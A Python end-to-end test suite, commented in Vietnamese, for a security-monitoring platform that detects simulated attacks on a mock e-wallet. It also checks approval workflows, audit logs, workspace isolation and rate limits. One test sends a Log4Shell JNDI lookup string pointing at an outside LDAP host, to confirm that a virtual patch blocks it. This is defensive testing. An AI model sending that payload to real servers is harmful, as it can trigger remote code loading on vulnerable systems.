"""Test E2E qua API (tầng T1: LLM giả). Theo kịch bản chính ở mục 11 của ba/project-plan.md."""
import time
from pathlib import Path

import httpx
import pytest

from app.target import simulator
from conftest import trial

SAMPLES = Path(__file__).resolve().parents[2] / "samples"


def _wait_incident(client, h, attack_type, timeout=15):
    t0 = time.time()
    while time.time() - t0 < timeout:
        for inc in client.get("/api/incidents", headers=h).json():
            d = client.get(f"/api/incidents/{inc['id']}", headers=h).json()
            if any(f["attack_type"] == attack_type for f in d["findings"]):
                return d
        time.sleep(0.5)
    raise AssertionError(f"Không thấy sự cố {attack_type}")


def test_trial_workspace_and_exposure(client):
    t0 = time.time()
    _, h, ws = trial(client)
    assert time.time() - t0 < 60
    ov = client.get("/api/overview", headers=h).json()
    assert ov["exposure_findings"] > 0 and ov["exposure_kev"] >= 3
    exp = client.get("/api/findings?kind=exposure", headers=h).json()
    kev_hits = {(f["vuln_id"], f["package"]) for f in exp if f["kev"]}
    for cve, pkg in [("CVE-2021-44228", "org.apache.logging.log4j:log4j-core"), ("CVE-2022-22965", "org.springframework:spring-beans"),
                     ("CVE-2017-5638", "org.apache.struts:struts2-core")]:
        assert (cve, pkg) in kev_hits
    # không có phát hiện sai trên các gói sạch của SBOM mẫu
    clean = {"com.squareup.okhttp3:okhttp", "com.google.code.gson:gson", "Alamofire"}
    assert not [f for f in exp if f["package"] in clean]
    top = exp[0]
    assert top["due_date"] and top["remediation"] and top["score"] >= 90
    pay = [f for f in exp if f["kev"] and "thanh toán" in f["title"].lower() or "Gateway" in f["title"]]
    assert pay


def test_account_takeover_full_flow(client):
    _, h, ws = trial(client)
    r = client.post("/api/simulate", json={"scenario": "account_takeover"}, headers=h)
    assert r.status_code == 200
    inc = _wait_incident(client, h, "account_takeover", timeout=30)
    assert inc["risk"] >= 70
    assert "user0042" in inc["entities"]["users"] and inc["evidence"]
    assert all("attack_id" not in e for e in inc["evidence"])
    acts = {p["action"]: p for p in inc["proposals"]}
    assert "lock_account" in acts and "notify_user" in acts
    for a in ("lock_account", "notify_user"):
        assert client.post(f"/api/proposals/{acts[a]['id']}/approve", headers=h).json()["ok"]
    audit = client.get("/api/audit", headers=h).json()
    assert len([a for a in audit if a["action"] == "approve"]) == 2
    # người dùng ví bị chặn và thấy cảnh báo tiếng Việt
    r = client.post(f"/momo/{ws}/api/login", json={"username": "user0042", "password": "momo123", "device": "iPhone 13 / iOS 17.5"})
    assert r.status_code == 423
    msg = r.json()["detail"]["notifications"][0]["message"]
    assert "cảnh báo" in msg.lower() and "T1078" not in msg
    # đã duyệt thì không duyệt lại được; nhật ký không có API sửa/xóa
    assert client.post(f"/api/proposals/{acts['lock_account']['id']}/approve", headers=h).status_code == 409
    assert client.delete("/api/audit", headers=h).status_code == 405
    # báo cáo sự cố: không viện dẫn tiêu chuẩn chưa xác minh
    rep = client.get(f"/api/incidents/{inc['id']}/report.md", headers=h).text
    assert "PCI DSS" not in rep and "Báo cáo sự cố" in rep


def test_block_ip_brute_force(client):
    _, h, ws = trial(client)
    client.post("/api/simulate", json={"scenario": "brute_force"}, headers=h)
    inc = _wait_incident(client, h, "brute_force", timeout=30)
    blk = [p for p in inc["proposals"] if p["action"] == "block_ip"]
    assert blk and blk[0]["target"] == "203.0.113.45"
    t0 = time.time()
    client.post(f"/api/proposals/{blk[0]['id']}/approve", headers=h)
    r = client.post(f"/momo/{ws}/api/login", json={"username": "user0001", "password": "x"}, headers={"x-forwarded-for": "203.0.113.45"})
    assert r.status_code == 403 and time.time() - t0 < 5
    # IP khác vẫn dùng bình thường
    assert client.post(f"/momo/{ws}/api/login", json={"username": "user0001", "password": "momo123"}, headers={"x-forwarded-for": "113.1.2.3"}).status_code == 200


@pytest.mark.parametrize("scenario,atype", [("ipn_forgery", "ipn_forgery"), ("idor", "idor_enumeration")])
def test_other_scenarios(client, scenario, atype):
    _, h, ws = trial(client)
    t0 = time.time()
    simulator.run_scenario(ws, scenario)
    assert time.time() - t0 < 30
    inc = _wait_incident(client, h, atype)
    assert inc["proposals"] and inc["summary"]


def test_reject_requires_reason(client):
    _, h, ws = trial(client)
    simulator.run_scenario(ws, "idor")
    inc = _wait_incident(client, h, "idor_enumeration")
    pid = inc["proposals"][0]["id"]
    assert client.post(f"/api/proposals/{pid}/reject", json={"reason": ""}, headers=h).status_code == 422
    assert client.post(f"/api/proposals/{pid}/reject", json={"reason": "Đã xác minh là kiểm thử nội bộ"}, headers=h).status_code == 200


def test_upload_package_json(client):
    _, h, ws = trial(client)
    t0 = time.time()
    with open(SAMPLES / "package.json", "rb") as f:
        r = client.post("/api/uploads/deps", files={"file": ("package.json", f, "application/json")}, headers=h)
    assert r.status_code == 200, r.text
    assert time.time() - t0 < 60
    up = r.json()
    fs = client.get(f"/api/findings?kind=exposure&upload_id={up['upload_id']}", headers=h).json()
    pk = {f["package"] for f in fs}
    assert {"lodash", "axios", "jquery"} <= pk and "dayjs" not in pk
    assert all(f["due_date"] and f["remediation"] for f in fs)
    bad = client.post("/api/uploads/deps", data={"text": "đây không phải file phụ thuộc", "filename": "abc.bin"}, headers=h)
    assert bad.status_code == 400 and "định dạng" in bad.json()["detail"]


def test_upload_nginx_log(client):
    _, h, ws = trial(client)
    with open(SAMPLES / "nginx_access.log", "rb") as f:
        r = client.post("/api/uploads/logs", files={"file": ("access.log", f, "text/plain")}, headers=h)
    assert r.status_code == 200, r.text
    d = r.json()
    assert d["format"] == "nginx" and d["incidents"]
    inc = client.get(f"/api/incidents/{d['incidents'][0]}", headers=h).json()
    assert "45.155.205.233" in inc["entities"]["ips"] and inc["evidence"]
    # người thật quên mật khẩu bị loại trừ, không thành sự cố
    dismissed = client.get(f"/api/findings?kind=anomaly&status=dismissed&upload_id={d['upload_id']}", headers=h).json()
    assert any("14.177.20.31" in f["entities"]["ips"] for f in dismissed)


def test_upload_unknown_format_needs_confirmation(client):
    _, h, ws = trial(client)
    with open(SAMPLES / "custom_gateway.log", "rb") as f:
        r = client.post("/api/uploads/logs", files={"file": ("gw.log", f, "text/plain")}, headers=h)
    d = r.json()
    assert d["status"] == "needs_confirmation" and d["mapping"]["fields"]["ip"] == 1 and d["preview"]
    r2 = client.post(f"/api/uploads/{d['upload_id']}/confirm", json={"mapping": d["mapping"]}, headers=h)
    assert r2.status_code == 200 and r2.json()["incidents"]


def test_public_api(client):
    _, h, ws = trial(client)
    assert client.get("/api/v1/incidents").status_code == 401
    assert client.get("/api/v1/incidents", headers={"X-API-Key": "sk_wrong"}).status_code == 401
    key = client.post("/api/keys", json={"label": "ci"}, headers=h).json()["key"]
    k = {"X-API-Key": key}
    now = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    logs = [{"ts": now, "ip": "198.18.0.9", "user": f"shopuser{i}", "endpoint": "/api/login", "method": "POST", "status": 401} for i in range(12)]
    r = client.post("/api/v1/logs?wait=true", json={"logs": logs}, headers=k)
    assert r.status_code == 202 and r.json()["accepted"] == 12
    incs = client.get("/api/v1/incidents", headers=k).json()
    assert any("198.18.0.9" in i["entities"].get("ips", []) for i in incs)
    sb = client.post("/api/v1/sbom", json={"asset_name": "Shop API", "components": [{"name": "lodash", "version": "4.17.20", "ecosystem": "npm"}]}, headers=k)
    assert sb.status_code == 200 and sb.json()["findings"]
    assert client.post("/api/v1/logs", json={"logs": []}, headers=k).status_code == 422
    assert client.post("/api/v1/logs", json={"logs": logs}, headers=k).json()["status"] == "processing"
    # thu hồi key
    kid = client.get("/api/keys", headers=h).json()[0]["id"]
    client.delete(f"/api/keys/{kid}", headers=h)
    assert client.get("/api/v1/findings", headers=k).status_code == 401


def test_api_rate_limit(client):
    _, h, ws = trial(client)
    k = {"X-API-Key": client.post("/api/keys", json={}, headers=h).json()["key"]}
    codes = [client.get("/api/v1/findings?kind=anomaly", headers=k).status_code for _ in range(62)]
    assert codes.count(429) >= 1 and codes[0] == 200


def test_workspace_isolation(client):
    _, h1, ws1 = trial(client)
    _, h2, ws2 = trial(client)
    simulator.run_scenario(ws1, "account_takeover")
    inc = _wait_incident(client, h1, "account_takeover")
    assert client.get(f"/api/incidents/{inc['id']}", headers=h2).status_code == 404
    assert not [i for i in client.get("/api/incidents", headers=h2).json() if i["id"] == inc["id"]]
    pid = inc["proposals"][0]["id"]
    assert client.post(f"/api/proposals/{pid}/approve", headers=h2).status_code == 404
    ids = ",".join(str(x) for x in inc["findings"][0]["evidence_ids"])
    assert client.get(f"/api/logs?ids={ids}", headers=h2).json() == []
    k2 = {"X-API-Key": client.post("/api/keys", json={}, headers=h2).json()["key"]}
    assert not [i for i in client.get("/api/v1/incidents", headers=k2).json() if i["id"] == inc["id"]]


def test_reset_demo(client):
    _, h, ws = trial(client)
    before = client.get("/api/overview", headers=h).json()["exposure_findings"]
    simulator.run_scenario(ws, "account_takeover")
    inc = _wait_incident(client, h, "account_takeover")
    p = [x for x in inc["proposals"] if x["action"] == "lock_account"][0]
    client.post(f"/api/proposals/{p['id']}/approve", headers=h)
    t0 = time.time()
    assert client.post("/api/reset", headers=h).status_code == 200
    assert time.time() - t0 < 10
    ov = client.get("/api/overview", headers=h).json()
    assert ov["open_incidents"] == 0 and ov["pending_proposals"] == 0 and ov["exposure_findings"] == before
    assert client.post(f"/momo/{ws}/api/login", json={"username": "user0042", "password": "momo123"}).status_code == 200


def test_login_lockout(client):
    from app.config import settings

    for _ in range(5):
        assert client.post("/api/auth/login", json={"username": settings.demo_username, "password": "sai"}).status_code == 401
    r = client.post("/api/auth/login", json={"username": settings.demo_username, "password": settings.demo_password})
    assert r.status_code == 423
    from app.db import session_scope
    from app.models import Account

    with session_scope() as db:  # mở khóa để test khác dùng được
        a = db.query(Account).filter_by(username=settings.demo_username).one()
        a.locked_until = None
    r = client.post("/api/auth/login", json={"username": settings.demo_username, "password": settings.demo_password})
    assert r.status_code == 200


def test_trial_rate_limit(client):
    from app.config import settings

    codes = [client.post("/api/auth/trial", headers={"x-forwarded-for": "100.64.9.9"}).status_code for _ in range(settings.trial_per_ip_per_day + 1)]
    assert codes[-1] == 429 and codes[0] == 200


def test_simulation_rate_limit(client):
    _, h, ws = trial(client)
    from app.security import rate_limiter

    for _ in range(10):
        assert rate_limiter.hit("sim:" + client.get("/api/auth/me", headers=h).json()["username"], 10, 3600)
    assert client.post("/api/simulate", json={"scenario": "idor"}, headers=h).status_code == 429


def test_simulator_never_uses_network(client, monkeypatch):
    """US-2.2: bộ mô phỏng không mở kết nối mạng thật nào."""
    _, h, ws = trial(client)

    def boom(*a, **k):
        raise AssertionError("Bộ mô phỏng định gửi request ra mạng!")

    monkeypatch.setattr(httpx.HTTPTransport, "handle_request", boom)
    monkeypatch.setattr(httpx.AsyncHTTPTransport, "handle_async_request", boom)
    for sc in simulator.SCENARIOS:
        res = simulator.run_scenario(ws, sc, analyze=False)
        assert res["requests"] > 0
    assert simulator.INTERNAL_BASE == "http://momo-mini.internal"
    # API mô phỏng không nhận tham số mục tiêu
    r = client.post("/api/simulate", json={"scenario": "idor", "target": "http://example.com"}, headers=h)
    assert r.status_code in (200, 429)


def test_fixed_account_has_sample_incident(client):
    from app.config import settings
    from app.db import session_scope
    from app.models import Account

    with session_scope() as db:
        ws = db.query(Account).filter_by(username=settings.demo_username).one().workspace_id
    simulator.run_scenario(ws, "brute_force")  # trong production chạy tự động lúc khởi động
    tok = client.post("/api/auth/login", json={"username": settings.demo_username, "password": settings.demo_password}).json()["token"]
    assert client.get("/api/incidents", headers={"Authorization": f"Bearer {tok}"}).json()


def test_sse_stream_requires_auth(client):
    assert client.get("/api/stream").status_code == 401


def test_health_and_docs(client):
    assert client.get("/health").json()["ok"]
    spec = client.get("/openapi.json").json()
    assert "/api/v1/logs" in spec["paths"] and "/api/v1/sbom" in spec["paths"]


def test_forgot_password_retriaged_across_ticks(client):
    """Tín hiệu bị phân loại sớm (mới chỉ có các lần sai) phải được phân loại lại khi người dùng đăng nhập được."""
    _, h, ws = trial(client)
    k = {"X-API-Key": client.post("/api/keys", json={}, headers=h).json()["key"]}
    t0 = time.time() - 120
    iso = lambda t: time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(t))  # noqa: E731
    base = {"ip": "113.170.1.2", "user": "lan", "device": "iPhone 13", "endpoint": "/api/login", "method": "POST"}
    fails = [{**base, "ts": iso(t0 + 15 * i), "status": 401} for i in range(5)]
    r1 = client.post("/api/v1/logs?wait=true", json={"logs": fails}, headers=k).json()
    assert r1["incidents"], r1
    inc_id = r1["incidents"][0]
    assert client.get(f"/api/incidents/{inc_id}", headers=h).json()["status"] == "open"
    client.post("/api/v1/logs?wait=true", json={"logs": [{**base, "ts": iso(t0 + 90), "status": 200}]}, headers=k)
    d = client.get(f"/api/incidents/{inc_id}", headers=h).json()
    assert d["status"] == "dismissed"
    assert all(p["status"] == "cancelled" for p in d["proposals"])
    assert any(a["action"] == "auto_dismiss" for a in client.get("/api/audit", headers=h).json())


def test_trial_disabled_and_ops_login(client):
    from app.config import settings

    settings.trial_enabled = False
    try:
        assert client.post("/api/auth/trial").status_code == 403
    finally:
        settings.trial_enabled = True
    r = client.post("/api/auth/login", json={"username": "devops", "password": "ops-test-pass"})
    assert r.status_code == 200 and r.json()["account"]["role"] == "analyst"  # devops là chuyên viên giám sát; trưởng nhóm là lead_sec_ops
    assert client.post("/api/auth/login", json={"username": "devops", "password": "sai"}).json()["detail"] == "Sai tên đăng nhập hoặc mật khẩu"


def test_pending_findings_are_retriaged(client):
    """Ca vùng xám giữ kết quả rule khi LLM bận (pending) phải được đánh giá lại khi LLM rảnh; ca rõ ràng do playbook xử lý ngay."""
    from app.agents import pipeline
    from app.db import session_scope
    from app.llm.client import llm
    from app.models import Finding

    _, h, ws = trial(client)
    k = {"X-API-Key": client.post("/api/keys", json={}, headers=h).json()["key"]}
    t0 = time.time() - 300
    iso = lambda t: time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(t))  # noqa: E731
    ip = "113.171.9.9"
    logs = [{"ip": ip, "user": u, "device": "Chrome", "endpoint": "/api/login", "method": "POST", "ts": iso(t0 + 20 * i), "status": 401}
            for i, u in enumerate(["minh", "lan", "minh", "lan", "minh", "lan"])]
    llm.set_mode("off")  # giả lập LLM bận
    try:
        client.post("/api/v1/logs?wait=true", json={"logs": logs}, headers=k)
    finally:
        llm.set_mode("fake")
    with session_scope() as db:
        f = db.query(Finding).filter_by(workspace_id=ws, rule_id="R-BRUTE").one()
        assert f.ai_status == "pending"
        pipeline.retriage_pending(db)
    with session_scope() as db:
        assert db.query(Finding).filter_by(workspace_id=ws, rule_id="R-BRUTE").one().ai_status == "done"


def test_each_judge_has_own_workspace(client):
    from app.config import settings
    from app.workspace import judge_usernames

    names = judge_usernames()
    assert len(names) == settings.judge_count
    wss = set()
    for n in names:
        r = client.post("/api/auth/login", json={"username": n, "password": settings.demo_password})
        assert r.status_code == 200, n
        wss.add(r.json()["workspace"]["id"])
    assert len(wss) == len(names)


def test_rule_author_draft_backtest_and_approve(client):
    """US-8.2: tác tử soạn rule cho CVE chưa có rule, chạy thử, chỉ tính vào tỷ lệ phủ khi được duyệt."""
    import yaml

    _, h, ws = trial(client)
    cve = "CVE-2017-5638"
    item = [c for c in client.get("/api/coverage", headers=h).json()["cve_items"] if c["key"] == cve][0]
    assert not item["rules"]
    d = client.post("/api/rules/drafts", json={"cve": cve}, headers=h).json()
    assert d["status"] == "draft" and d["backtest"]["scanned"] >= 0
    assert yaml.safe_load(d["yaml"])["tags"] == ["cve.2017-5638"]
    cov1 = client.get("/api/coverage", headers=h).json()
    assert not [c for c in cov1["cve_items"] if c["key"] == cve][0]["rules"]  # chưa duyệt thì chưa tính
    assert client.post(f"/api/rules/drafts/{d['id']}/reject", json={"reason": ""}, headers=h).status_code == 422
    assert client.post(f"/api/rules/drafts/{d['id']}/approve", json={}, headers=h).json()["status"] == "approved"
    cov2 = client.get("/api/coverage", headers=h).json()
    assert [c for c in cov2["cve_items"] if c["key"] == cve][0]["rules"]
    assert any(a["action"] == "rule_approve" for a in client.get("/api/audit", headers=h).json())


def test_vulnerability_decisions(client):
    import datetime as dt

    _, h, ws = trial(client)
    exp = client.get("/api/findings?kind=exposure&status=open", headers=h).json()
    kev = [f for f in exp if f["kev"]][0]
    other = [f for f in exp if not f["kev"]][0]
    assert client.post(f"/api/findings/{kev['id']}/decision", json={"decision": "accept_risk", "reason": "chờ bản vá của nhà cung cấp",
                       "until": (dt.date.today() + dt.timedelta(days=45)).isoformat()}, headers=h).status_code == 422  # KEV tối đa 30 ngày
    assert client.post(f"/api/findings/{other['id']}/decision", json={"decision": "accept_risk", "reason": "",
                       "until": (dt.date.today() + dt.timedelta(days=10)).isoformat()}, headers=h).status_code == 422  # thiếu lý do
    r = client.post(f"/api/findings/{other['id']}/decision", json={"decision": "accept_risk", "reason": "tài sản nội bộ, đã chặn ở WAF",
                    "until": (dt.date.today() + dt.timedelta(days=10)).isoformat()}, headers=h).json()
    assert r["status"] == "accepted" and r["accept_reason"]
    assert client.post(f"/api/findings/{kev['id']}/decision", json={"decision": "assign"}, headers=h).json()["status"] == "in_progress"
    assert client.post(f"/api/findings/{kev['id']}/decision", json={"decision": "patched"}, headers=h).json()["status"] == "resolved"
    acts = {a["action"] for a in client.get("/api/audit", headers=h).json()}
    assert {"vuln_accept_risk", "vuln_assign", "vuln_patched"} <= acts


def test_rule_tuning_suggestion_and_apply(client):
    from app.db import session_scope
    from app.models import Finding

    _, h, ws = trial(client)
    with session_scope() as db:  # 6 tín hiệu R-BRUTE bị đánh giá là bình thường, 1 tấn công
        for i in range(7):
            db.add(Finding(workspace_id=ws, kind="anomaly", status="dismissed" if i < 6 else "open", title="t", rule_id="R-BRUTE",
                           signal_key=f"R-BRUTE:ip:10.0.0.{i}", evidence_ids=[], entities={}))
    sug = {s["rule"]: s for s in client.get("/api/rules/tuning", headers=h).json()}
    assert sug["R-BRUTE"]["suggested"] == 6 and "backtest" in sug["R-BRUTE"]
    assert sug["R-IPN"]["suggested"] is None
    assert client.post("/api/rules/tuning", json={"rule": "R-BRUTE", "value": 99}, headers=h).status_code == 400
    r = client.post("/api/rules/tuning", json={"rule": "R-BRUTE", "value": 6}, headers=h).json()
    assert r["old"] == 5 and r["value"] == 6
    from app.agents.pipeline import ws_thresholds
    with session_scope() as db:
        assert ws_thresholds(db, ws)["BRUTE_FAILS"] == 6
    assert any(a["action"] == "rule_tune" for a in client.get("/api/audit", headers=h).json())


def test_brute_force_never_locks_victim_accounts(client):
    """Nghiệp vụ ví: dò mật khẩu chỉ chặn IP, không đề xuất khóa tài khoản nạn nhân."""
    _, h, ws = trial(client)
    simulator.run_scenario(ws, "brute_force")
    inc = _wait_incident(client, h, "brute_force")
    acts = {p["action"] for p in inc["proposals"]}
    assert "block_ip" in acts and "lock_account" not in acts and acts <= {"block_ip", "enable_login_throttle"}


def test_customer_status_after_approval(client):
    _, h, ws = trial(client)
    simulator.run_scenario(ws, "account_takeover")
    inc = _wait_incident(client, h, "account_takeover")
    for p in inc["proposals"]:
        if p["action"] in ("lock_account", "notify_user"):
            client.post(f"/api/proposals/{p['id']}/approve", headers=h)
    d = client.get(f"/api/incidents/{inc['id']}", headers=h).json()
    acc = [a for a in d["customer"]["accounts"] if a["username"] == "user0042"][0]
    assert acc["locked"] and acc["sessions_revoked"] and acc["notified"] >= 1 and acc["last_message"]
    allc = client.get("/api/customers/status", headers=h).json()
    assert any(a["username"] == "user0042" and a["locked"] for a in allc["accounts"])


def test_exploit_scan_links_vulnerable_asset(client):
    """Dò khai thác Log4Shell/Spring4Shell: sự cố liên kết với CVE tài sản đang dính, lỗ hổng gắn cờ đang bị dò khai thác."""
    _, h, ws = trial(client)
    simulator.run_scenario(ws, "exploit_scan")
    inc = _wait_incident(client, h, "exploit_attempt")
    assert {"CVE-2021-44228", "CVE-2022-22965"} & set(inc["related_vulns"])
    assert inc["risk"] >= 80 and {p["action"] for p in inc["proposals"]} == {"block_ip", "enable_virtual_patch"}
    exp = client.get("/api/findings?kind=exposure&status=open", headers=h).json()
    assert any(f["vuln_id"] == "CVE-2021-44228" and f["exploit_seen"] for f in exp)


def _approve(client, h, inc, action):
    p = [x for x in inc["proposals"] if x["action"] == action][0]
    r = client.post(f"/api/proposals/{p['id']}/approve", headers=h).json()
    assert r["ok"], r
    return p


def test_virtual_patch_blocks_exploit_after_approval(client):
    _, h, ws = trial(client)
    simulator.run_scenario(ws, "exploit_scan")
    inc = _wait_incident(client, h, "exploit_attempt")
    _approve(client, h, inc, "enable_virtual_patch")
    r = client.get(f"/momo/{ws}/api/me", headers={"user-agent": "${jndi:ldap://203.0.113.200/a}", "x-forwarded-for": "198.18.9.9"})
    assert r.status_code == 403 and "lớp bảo vệ" in r.json()["detail"]
    assert client.get(f"/momo/{ws}/api/me", headers={"x-forwarded-for": "198.18.9.9"}).status_code == 401  # request thường vẫn qua
    assert any(x["kind"] == "virtual_patch" for x in client.get("/api/prevention", headers=h).json())


def test_login_throttle_after_approval(client):
    _, h, ws = trial(client)
    simulator.run_scenario(ws, "brute_force")
    inc = _wait_incident(client, h, "brute_force")
    _approve(client, h, inc, "enable_login_throttle")
    codes = [client.post(f"/momo/{ws}/api/login", json={"username": "user0005", "password": "sai"}, headers={"x-forwarded-for": "198.18.7.7"}).status_code
             for _ in range(12)]
    assert codes[-1] == 429 and codes[0] == 401


def test_beneficiary_cooldown_blocks_fast_cashout(client):
    _, h, ws = trial(client)
    simulator.run_scenario(ws, "account_takeover")
    inc = _wait_incident(client, h, "account_takeover")
    _approve(client, h, inc, "enable_beneficiary_cooldown")
    from app.db import session_scope
    from app.models import WalletTxn
    from app.target.simulator import ATTACKER_ACCOUNT

    from app.models import WalletUser

    with session_scope() as db:
        before = db.query(WalletTxn).filter_by(workspace_id=ws, to_account=ATTACKER_ACCOUNT).count()
        db.query(WalletUser).filter_by(workspace_id=ws, username="user0042").one().balance = 15_000_000
    simulator.run_scenario(ws, "account_takeover", analyze=False)  # lần 2: tài khoản chưa khóa, nhưng đã bật thời gian chờ
    with session_scope() as db:
        assert db.query(WalletTxn).filter_by(workspace_id=ws, to_account=ATTACKER_ACCOUNT).count() == before
